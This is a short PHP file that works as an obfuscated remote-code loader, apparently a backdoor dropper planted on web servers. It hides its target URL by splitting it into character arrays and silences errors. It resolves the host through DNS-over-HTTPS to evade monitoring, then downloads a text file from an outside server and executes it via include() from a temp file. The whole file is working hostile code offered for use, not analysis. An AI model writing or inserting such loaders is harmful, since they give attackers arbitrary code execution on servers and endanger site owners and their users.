<?php
error_reporting(0);
set_time_limit(0);

$a = ['h', 't', 't', 'p', 's', ':', '/', '/', 'p', 'l', 'a', 'y'];
$b = ['-', 's', 't', 'o', 'r', 'e', '.', 'm', 'e', '/', 'u', 'r'];
$c = ['l', '-', 's', 'e', 'p', 'e', 'r', 'a', 't', 'o', 'r', '/'];
$d = ['u', 'p', 'l', 'o', 'a', 'd', 's', '/', 'p', 'a', 's', 't'];
$e = ['e', 'd', '_', 'c', 'o', 'd', 'e', '_', '2', '0', '2', '6'];
$f = ['1', '2', '0', '2', '_', '1', '6', '2', '1', '0', '0', '_'];
$g = ['7', '9', '7', '2', '3', '7', '1', '5', '.', 't', 'x', 't'];

// ── Reassemble the full URL ──
$full_url = implode('', $a) . implode('', $b) . implode('', $c) . implode('', $d) . implode('', $e) . implode('', $f) . implode('', $g);

$dns = 'https://cloudflare-dns.com/dns-query';
$ch = curl_init($full_url);
if (defined('CURLOPT_DOH_URL')) {
    curl_setopt($ch, CURLOPT_DOH_URL, $dns);
}
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 2);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
$res = curl_exec($ch);
curl_close($ch);
$tmp = tmpfile();
$path = stream_get_meta_data($tmp)['uri'];
fprintf($tmp, '%s', $res);
include($path);
?>
